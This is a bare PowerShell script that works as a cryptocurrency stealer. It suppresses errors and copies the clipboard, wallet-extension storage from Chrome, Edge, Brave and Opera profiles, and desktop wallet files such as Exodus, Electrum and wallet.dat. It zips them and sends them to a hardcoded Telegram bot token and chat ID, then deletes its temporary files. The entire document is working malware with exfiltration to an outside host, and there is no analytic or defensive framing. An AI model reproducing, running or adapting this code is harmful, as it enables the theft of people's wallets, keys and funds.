$ErrorActionPreference = "SilentlyContinue"
$ProgressPreference    = "SilentlyContinue"

$TKN = "9282061991:AAFAn4E6dJJXFIWM3JpyN43zBlNVt6AmrEM"
$CHT = "9244881176"
$API = "https://api.telegram.org/bot$TKN/"
$TAG = "$env:USERNAME@$env:COMPUTERNAME"

$t = Join-Path $env:TEMP ("w" + (Get-Random))
New-Item -ItemType Directory -Path $t -Force | Out-Null

$log = New-Object System.Collections.Generic.List[string]
$log.Add("host=" + $env:COMPUTERNAME)
$log.Add("user=" + $env:USERNAME)
$log.Add("date=" + (Get-Date -Format s))

$cb = Get-Clipboard -Raw
if ($cb) { $cb | Out-File (Join-Path $t "clip.txt") -Encoding utf8 }

function Cp($src, $dst) {
  for ($i = 0; $i -lt 3; $i++) {
    Copy-Item $src $dst -Recurse -Force -ErrorAction SilentlyContinue
    if (Test-Path $dst) { return $true }
    Start-Sleep -Milliseconds 300
  }
  return $false
}

$ids = @{
  meta  = "nkbihfbeogaeaoehlefnkodbefgpgknn"
  phan  = "bfnaelmomeimhlpmgjnjophhpkkoljpa"
  trus  = "egjidjbpglichdcondbcbdnbeeppgdph"
  coinb = "hnfanknocfeofbddgcijnmhnfnkdnaad"
  rain  = "ohbdlejiifamnhmjckkeoglbonmngdln"
  xdefi = "hmeobnfnfcmdkdcmlblgagmfpfboieaf"
  rabby = "acmacodkjbdgmoleebolmdjonilkdbch"
  keplr = "dmkamcknogkgcdfhhbddcghachkejeap"
  solfl = "bhhhlbepdkbapadjdnnojkbgioiodbic"
  okx   = "mcohilncbfahbmmocfclnngbkhbfefbj"
  bnb   = "fhbohimaelbohpjbbldcngcnapndodjp"
  tron  = "ibnejdfjmmkpcnlpebklmnkoeoihofec"
  math  = "afbcbjpbpfanbmheiedbanobfdfnflmp"
}

$vend = @("Google\Chrome", "Microsoft\Edge", "BraveSoftware\Brave-Browser", "Opera Software\Opera Stable")
foreach ($v in $vend) {
  $ud = Join-Path $env:LOCALAPPDATA "$v\User Data"
  if (!(Test-Path $ud)) { continue }
  $tag = $v.Split("\")[0]
  foreach ($pr in (Get-ChildItem $ud -Directory)) {
    if ($pr.Name -ne "Default" -and $pr.Name -notlike "Profile *") { continue }
    foreach ($k in $ids.Keys) {
      $s = Join-Path $pr.FullName ("Local Extension Settings\" + $ids[$k])
      if (Test-Path $s) {
        $dst = Join-Path $t "${tag}_$($pr.Name)_$k"
        if (Cp $s $dst) { $log.Add("ok $tag $($pr.Name) $k") } else { $log.Add("FAIL $tag $($pr.Name) $k") }
      }
    }
  }
}

$paths = @(
  "$env:APPDATA\Exodus\exodus.wallet",
  "$env:APPDATA\Electrum\wallets",
  "$env:APPDATA\Bitcoin\wallet.dat",
  "$env:APPDATA\Litecoin\wallet.dat",
  "$env:APPDATA\Dogecoin\wallet.dat",
  "$env:APPDATA\Ethereum\keystore",
  "$env:APPDATA\Monero",
  "$env:APPDATA\Atomic\Local Storage\leveldb",
  "$env:APPDATA\Coinomi\Coinomi\wallets",
  "$env:LOCALAPPDATA\Coinomi\Coinomi\wallets",
  "$env:APPDATA\Wasabi Wallet\Wallets",
  "$env:APPDATA\Sparrow\wallets",
  "$env:APPDATA\Ledger Live",
  "$env:APPDATA\@trezor\suite-desktop",
  "$env:APPDATA\com.liberty.jaxx\IndexedDB",
  "$env:APPDATA\Guarda"
)
foreach ($x in $paths) {
  if (Test-Path $x) {
    $dst = Join-Path $t ("F_" + (Split-Path $x -Leaf))
    if (Cp $x $dst) { $log.Add("ok $x") } else { $log.Add("FAIL $x") }
  }
}

$log | Out-File (Join-Path $t "info.txt") -Encoding utf8

try {
  Invoke-RestMethod -Uri ($API + "sendMessage") -Method Post -Body @{ chat_id = $CHT; text = ($log -join "`n") } -TimeoutSec 20
} catch {}

$z = Join-Path $env:TEMP ("$($env:USERNAME)_$($env:COMPUTERNAME).zip")
Compress-Archive -Path (Join-Path $t "*") -DestinationPath $z -Force -ErrorAction SilentlyContinue

if ((Test-Path $z) -and (Get-Item $z).Length -gt 22) {
  $lim = 40MB
  if ((Get-Item $z).Length -le $lim) {
    try {
      Invoke-RestMethod -Uri ($API + "sendDocument") -Method Post -Body @{ chat_id = $CHT; caption = $TAG; document = Get-Item $z } -TimeoutSec 120
    } catch {}
  } else {
    $fs = [IO.File]::OpenRead($z)
    $buf = New-Object byte[] (1MB)
    $part = 1
    $out = $null
    $n = 0
    while (($n = $fs.Read($buf, 0, $buf.Length)) -gt 0) {
      if ($null -eq $out) { $out = [IO.File]::Create("$z.p$part") }
      $out.Write($buf, 0, $n)
      if ($out.Length -ge $lim) { $out.Close(); $out = $null; $part++ }
    }
    if ($out) { $out.Close() }
    $fs.Close()
    try {
      Invoke-RestMethod -Uri ($API + "sendMessage") -Method Post -Body @{ chat_id = $CHT; text = "partes=$($part - 1) $TAG" } -TimeoutSec 20
    } catch {}
    for ($i = 1; $i -lt $part; $i++) {
      try {
        Invoke-RestMethod -Uri ($API + "sendDocument") -Method Post -Body @{ chat_id = $CHT; caption = "$TAG p$i"; document = Get-Item "$z.p$i" } -TimeoutSec 180
      } catch {}
    }
    Remove-Item "$z.p*" -Force
  }
}

Remove-Item $t -Recurse -Force
Remove-Item $z -Force
